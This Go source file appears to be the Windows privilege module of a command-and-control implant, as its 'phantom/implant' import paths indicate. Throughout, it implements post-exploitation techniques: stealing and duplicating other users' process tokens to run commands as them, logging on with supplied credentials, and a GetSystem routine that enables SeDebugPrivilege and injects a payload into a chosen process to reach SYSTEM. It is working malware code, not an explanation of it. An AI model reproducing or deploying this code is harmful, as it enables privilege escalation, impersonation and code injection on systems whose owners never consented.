//go:build windows
// +build windows

package priv


import (

	"log"

	"bytes"
	"encoding/binary"
	"fmt"
	"os/exec"
	"runtime"
	"syscall"

	"golang.org/x/sys/windows"
	"golang.org/x/sys/windows/registry"

	"github.com/cryptdefender3232/phantom/implant/phantom/ps"
	"github.com/cryptdefender3232/phantom/implant/phantom/syscalls"
	"github.com/cryptdefender3232/phantom/implant/phantom/taskrunner"
)

const (
	THREAD_ALL_ACCESS             = windows.STANDARD_RIGHTS_REQUIRED | windows.SYNCHRONIZE | 0xffff
	SECURITY_MANDATORY_LOW_RID    = 0x00001000
	SECURITY_MANDATORY_MEDIUM_RID = 0x00002000
	SECURITY_MANDATORY_HIGH_RID   = 0x00003000
	SECURITY_MANDATORY_SYSTEM_RID = 0x00004000
)

type PrivilegeInfo struct {
	Name             string
	Description      string
	Enabled          bool
	EnabledByDefault bool
	Removed          bool
	UsedForAccess    bool
}

var CurrentToken windows.Token

func SePrivEnable(s string) error {
	var tokenHandle windows.Token
	thsHandle := windows.CurrentProcess()

	windows.OpenProcessToken(
		thsHandle,
		windows.TOKEN_ADJUST_PRIVILEGES,
		&tokenHandle,
	)
	var luid windows.LUID
	err := windows.LookupPrivilegeValue(nil, windows.StringToUTF16Ptr(s), &luid)
	if err != nil {
		log.Println("LookupPrivilegeValueW failed", err)
		return err
	}
	privs := windows.Tokenprivileges{}
	privs.PrivilegeCount = 1
	privs.Privileges[0].Luid = luid
	privs.Privileges[0].Attributes = windows.SE_PRIVILEGE_ENABLED
	err = windows.AdjustTokenPrivileges(tokenHandle, false, &privs, 0, nil, nil)
	if err != nil {
		log.Println("AdjustTokenPrivileges failed", err)
		return err
	}
	return nil
}

func RevertToSelf() error {
	err := windows.RevertToSelf()
	if err != nil {
		log.Printf("RevertToSelf Error: %v\n", err)
	}
	err = windows.CloseHandle(windows.Handle(CurrentToken))
	if err != nil {
		log.Printf("CloseHandle Error: %v\n", err)
	}
	CurrentToken = windows.Token(0)
	return err
}

func TRevertToSelf() error {
	return windows.RevertToSelf()
}

func getPrimaryToken(pid uint32) (*windows.Token, error) {
	handle, err := windows.OpenProcess(windows.PROCESS_QUERY_INFORMATION, true, pid)
	if err != nil {
		log.Println("OpenProcess failed")
		return nil, err
	}
	defer windows.CloseHandle(handle)
	var token windows.Token
	if err = windows.OpenProcessToken(handle, windows.TOKEN_DUPLICATE|windows.TOKEN_ASSIGN_PRIMARY|windows.TOKEN_QUERY, &token); err != nil {
		log.Println("OpenProcessToken failed")
		return nil, err
	}
	return &token, err
}

func enableCurrentThreadPrivilege(privilegeName string) error {
	ct, err := windows.GetCurrentThread()
	if err != nil {
		log.Println("GetCurrentThread failed", err)
		return err
	}
	var t windows.Token
	err = windows.OpenThreadToken(ct, windows.TOKEN_QUERY|windows.TOKEN_ADJUST_PRIVILEGES, true, &t)
	if err != nil {
		log.Println("openThreadToken failed", err)
		return err
	}
	defer windows.CloseHandle(windows.Handle(t))

	var tp windows.Tokenprivileges

	privStr, err := windows.UTF16PtrFromString(privilegeName)
	if err != nil {
		return err
	}
	err = windows.LookupPrivilegeValue(nil, privStr, &tp.Privileges[0].Luid)
	if err != nil {
		log.Println("lookupPrivilegeValue failed")
		return err
	}
	tp.PrivilegeCount = 1
	tp.Privileges[0].Attributes = windows.SE_PRIVILEGE_ENABLED
	return windows.AdjustTokenPrivileges(t, false, &tp, 0, nil, nil)
}

func impersonateProcess(pid uint32) (newToken windows.Token, err error) {
	var attr windows.SecurityAttributes
	var requiredPrivileges = []string{"SeAssignPrimaryTokenPrivilege", "SeIncreaseQuotaPrivilege"}
	primaryToken, err := getPrimaryToken(pid)

	if err != nil {
		log.Println("getPrimaryToken failed:", err)
		return
	}
	defer primaryToken.Close()

	err = syscalls.ImpersonateLoggedOnUser(*primaryToken)
	if err != nil {
		log.Println("impersonateLoggedOnUser failed:", err)
		return
	}
	err = windows.DuplicateTokenEx(*primaryToken, windows.TOKEN_ALL_ACCESS, &attr, windows.SecurityDelegation, windows.TokenPrimary, &newToken)
	if err != nil {
		log.Println("duplicateTokenEx failed:", err)
		return
	}
	for _, priv := range requiredPrivileges {
		err = enableCurrentThreadPrivilege(priv)
		if err != nil {
			log.Println("Failed to set priv", priv)
			return
		}
	}
	return
}

func impersonateUser(username string) (token windows.Token, err error) {
	if username == "" {
		err = fmt.Errorf("username can't be empty")
		return
	}

	p, err := ps.Processes(true)
	if err != nil {
		return
	}
	for _, proc := range p {
		if proc.Owner() == username {
			token, err = impersonateProcess(uint32(proc.Pid()))
			log.Printf("[%d] %s\n", proc.Pid(), proc.Executable())
			if err == nil {
				log.Println("Got token for process", proc.Pid(), proc.Executable())
				return
			}
		}
	}
	windows.RevertToSelf()
	err = fmt.Errorf("Could not acquire a token belonging to %s", username)
	return
}

func MakeToken(domain string, username string, password string, logonType uint32) error {
	var token windows.Token
	if logonType == 0 {
		logonType = syscalls.LOGON32_LOGON_NEW_CREDENTIALS
	}

	pd, err := windows.UTF16PtrFromString(domain)
	if err != nil {
		return err
	}
	pu, err := windows.UTF16PtrFromString(username)
	if err != nil {
		return err
	}
	pp, err := windows.UTF16PtrFromString(password)
	if err != nil {
		return err
	}
	if logonType == syscalls.LOGON32_LOGON_NEW_CREDENTIALS {
		err = syscalls.LogonUser(pu, pd, pp, logonType, syscalls.LOGON32_PROVIDER_WINNT50, &token)
	} else {
		err = syscalls.LogonUser(pu, pd, pp, logonType, syscalls.LOGON32_PROVIDER_DEFAULT, &token)
	}
	if err != nil {
		log.Printf("LogonUser failed: %v\n", err)
		return err
	}
	err = syscalls.ImpersonateLoggedOnUser(token)
	if err != nil {
		log.Println("impersonateLoggedOnUser failed:", err)
		return err
	}
	CurrentToken = token
	return err
}

func createRegistryKey(keyPath string) error {
	_, _, err := registry.CreateKey(registry.CURRENT_USER, keyPath, registry.SET_VALUE|registry.QUERY_VALUE)
	if err != nil {
		return err
	}

	return nil
}

func deleteRegistryKey(keyPath, keyName string) (err error) {
	key, err := registry.OpenKey(registry.CURRENT_USER, keyPath, registry.QUERY_VALUE|registry.SET_VALUE)
	if err != nil {
		return
	}
	err = registry.DeleteKey(key, keyName)
	return
}

func RunAs(username string, domain string, password string, program string, args string, show int, netonly bool) (err error) {
	u, err := windows.UTF16PtrFromString(username)
	if err != nil {
		log.Printf("Invalid username\n")
		return
	}
	d, err := windows.UTF16PtrFromString(domain)
	if err != nil {
		log.Printf("Invalid domain\n")
		return
	}
	p, err := windows.UTF16PtrFromString(password)
	if err != nil {
		log.Printf("Invalid password\n")
		return
	}
	prog, err := windows.UTF16PtrFromString(program)
	if err != nil {
		log.Printf("Invalid program\n")
		return
	}
	var cmd *uint16
	if len(args) > 0 {
		cmd, err = windows.UTF16PtrFromString(fmt.Sprintf("%s %s", program, args))
		if err != nil {
			log.Printf("Invalid prog args\n")
			return
		}
	}
	var e *uint16
	var di *uint16

	si := &syscalls.StartupInfoEx{
		StartupInfo: windows.StartupInfo{
			Flags:      windows.STARTF_USESHOWWINDOW,
			ShowWindow: uint16(show),
		},
	}
	pi := &windows.ProcessInformation{}
	var logonFlags uint32 = 0
	if netonly {
		logonFlags = 2
	}
	err = syscalls.CreateProcessWithLogonW(u, d, p, logonFlags, prog, cmd, 0, e, di, si, pi)
	if err != nil {
		log.Printf("CreateProcessWithLogonW failed: %v\n", err)
	}
	return
}

func RunProcessAsUser(username, command, args string) (out string, err error) {
	token, err := impersonateUser(username)
	if err != nil {
		log.Println("Could not impersonate user", username)
		return
	}
	cmd := exec.Command(command, args)
	cmd.SysProcAttr = &windows.SysProcAttr{
		Token: syscall.Token(token),
	}
	log.Printf("Starting %s as %s\n", command, username)
	output, err := cmd.Output()
	if err != nil {
		log.Println("Command failed:", err)
		return
	}
	out = string(output)
	return
}

func Impersonate(username string) (token windows.Token, err error) {
	token, err = impersonateUser(username)
	if err != nil {
		log.Println("impersonateUser failed:", err)
		return
	}
	CurrentToken = token
	return
}

func GetSystem(data []byte, hostingProcess string) (err error) {
	runtime.LockOSThread()
	defer runtime.UnlockOSThread()

	procs, _ := ps.Processes(false)
	for _, p := range procs {
		if p.Executable() == hostingProcess {
			err = SePrivEnable("SeDebugPrivilege")
			if err != nil {
				log.Println("SePrivEnable failed:", err)
				return
			}
			err = taskrunner.RemoteTask(p.Pid(), data, false)
			if err != nil {
				log.Println("RemoteTask failed:", err)
				return
			}
			break
		}
	}
	return
}

func getProcessIntegrityLevel(processToken windows.Token) (string, error) {
	var tokenIntegrityBufferSize uint32

	windows.GetTokenInformation(processToken, windows.TokenIntegrityLevel, nil, 0, &tokenIntegrityBufferSize)

	if tokenIntegrityBufferSize < 4 {
		log.Println("TokenIntegrityBuffer is too small (must be at least 4 bytes)")
		return "Unknown", nil
	}

	tokenIntegrityBuffer := make([]byte, tokenIntegrityBufferSize)

	err := windows.GetTokenInformation(processToken,
		windows.TokenIntegrityLevel,
		&tokenIntegrityBuffer[0],
		tokenIntegrityBufferSize,
		&tokenIntegrityBufferSize,
	)

	if err != nil {
		log.Println("Error in call to GetTokenInformation (integrity): ", err)
		return "", err
	}


	var privilegeLevel uint32 = binary.LittleEndian.Uint32(tokenIntegrityBuffer[tokenIntegrityBufferSize-4:])

	if privilegeLevel < SECURITY_MANDATORY_LOW_RID {
		return "Untrusted", nil
	} else if privilegeLevel < SECURITY_MANDATORY_MEDIUM_RID {
		return "Low", nil
	} else if privilegeLevel >= SECURITY_MANDATORY_MEDIUM_RID && privilegeLevel < SECURITY_MANDATORY_HIGH_RID {
		return "Medium", nil
	} else if privilegeLevel >= SECURITY_MANDATORY_HIGH_RID {
		return "High", nil
	}

	return "Unknown", nil
}

func lookupPrivilegeNameByLUID(luid uint64) (string, string, error) {

	nameBuffer := make([]uint16, 256)
	nameBufferSize := uint32(len(nameBuffer))
	displayNameBuffer := make([]uint16, 256)
	displayNameBufferSize := uint32(len(displayNameBuffer))

	systemName := ""

	var langID uint32

	err := syscalls.LookupPrivilegeNameW(systemName, &luid, &nameBuffer[0], &nameBufferSize)

	if err != nil {
		return "", "", err
	}

	err = syscalls.LookupPrivilegeDisplayNameW(systemName, &nameBuffer[0], &displayNameBuffer[0], &displayNameBufferSize, &langID)

	if err != nil {
		return syscall.UTF16ToString(nameBuffer), "", err
	}

	return syscall.UTF16ToString(nameBuffer), syscall.UTF16ToString(displayNameBuffer), nil
}

func GetPrivs() ([]PrivilegeInfo, string, string, error) {
	var tokenHandle windows.Token

	var integrity string

	var processName string

	var tokenInfoBufferSize uint32

	currentProcHandle := windows.CurrentProcess()

	sessionPID, err := windows.GetProcessId(currentProcHandle)

	if err != nil {
		log.Println("Could not get PID for current process: ", err)
	} else {
		processInformation, err := ps.FindProcess(int(sessionPID), false)

		if err != nil {
			log.Printf("Could not get process information for PID %d: %v\n", sessionPID, err)
		}

		if processInformation != nil {
			processName = processInformation.Executable()
		}
	}

	err = windows.OpenProcessToken(currentProcHandle, windows.TOKEN_QUERY, &tokenHandle)

	if err != nil {
		log.Println("Could not open process token: ", err)
		return nil, integrity, processName, err
	}

	windows.GetTokenInformation(tokenHandle, windows.TokenPrivileges, nil, 0, &tokenInfoBufferSize)

	tokenInfoBuffer := bytes.NewBuffer(make([]byte, tokenInfoBufferSize))

	err = windows.GetTokenInformation(tokenHandle,
		windows.TokenPrivileges,
		&tokenInfoBuffer.Bytes()[0],
		uint32(tokenInfoBuffer.Len()),
		&tokenInfoBufferSize,
	)

	if err != nil {
		log.Println("Error in call to GetTokenInformation (privileges): ", err)
		return nil, integrity, processName, err
	}

	var privilegeCount uint32
	err = binary.Read(tokenInfoBuffer, binary.LittleEndian, &privilegeCount)

	if err != nil {
		log.Println("Could not read the number of privileges from the token information.")
		return nil, integrity, processName, err
	}


	privInfo := make([]PrivilegeInfo, int(privilegeCount))

	for index := 0; index < int(privilegeCount); index++ {

		var luid uint64

		var attributes uint32

		var currentPrivInfo PrivilegeInfo

		err = binary.Read(tokenInfoBuffer, binary.LittleEndian, &luid)
		if err != nil {
			log.Println("Could not read the LUID from the binary stream: ", err)
			return privInfo, integrity, processName, err
		}

		err = binary.Read(tokenInfoBuffer, binary.LittleEndian, &attributes)
		if err != nil {
			log.Println("Could not read the attributes from the binary stream: ", err)
			return privInfo, integrity, processName, err
		}

		currentPrivInfo.Name, currentPrivInfo.Description, err = lookupPrivilegeNameByLUID(luid)
		if err != nil {
			log.Println("Could not get privilege info based on the LUID: ", err)
			return privInfo, integrity, processName, err
		}

		currentPrivInfo.EnabledByDefault = (attributes & windows.SE_PRIVILEGE_ENABLED_BY_DEFAULT) > 0
		currentPrivInfo.UsedForAccess = (attributes & windows.SE_PRIVILEGE_USED_FOR_ACCESS) > 0
		currentPrivInfo.Enabled = (attributes & windows.SE_PRIVILEGE_ENABLED) > 0
		currentPrivInfo.Removed = (attributes & windows.SE_PRIVILEGE_REMOVED) > 0

		privInfo[index] = currentPrivInfo
	}

	integrity, err = getProcessIntegrityLevel(tokenHandle)

	if err != nil {
		return privInfo, "Could not determine integrity level", processName, err
	}

	return privInfo, integrity, processName, nil
}

func CurrentTokenOwner() (string, error) {
	currToken := CurrentToken
	if currToken == 0 {
		currToken = windows.GetCurrentProcessToken()
	}
	return TokenOwner(currToken)
}

func TokenOwner(hToken windows.Token) (string, error) {
	tokenUser, err := hToken.GetTokenUser()
	if err != nil {
		return "", err
	}
	user, domain, _, err := tokenUser.User.Sid.LookupAccount("")
	if err != nil {
		return "", err
	}
	return fmt.Sprintf(`%s\%s`, domain, user), err
}
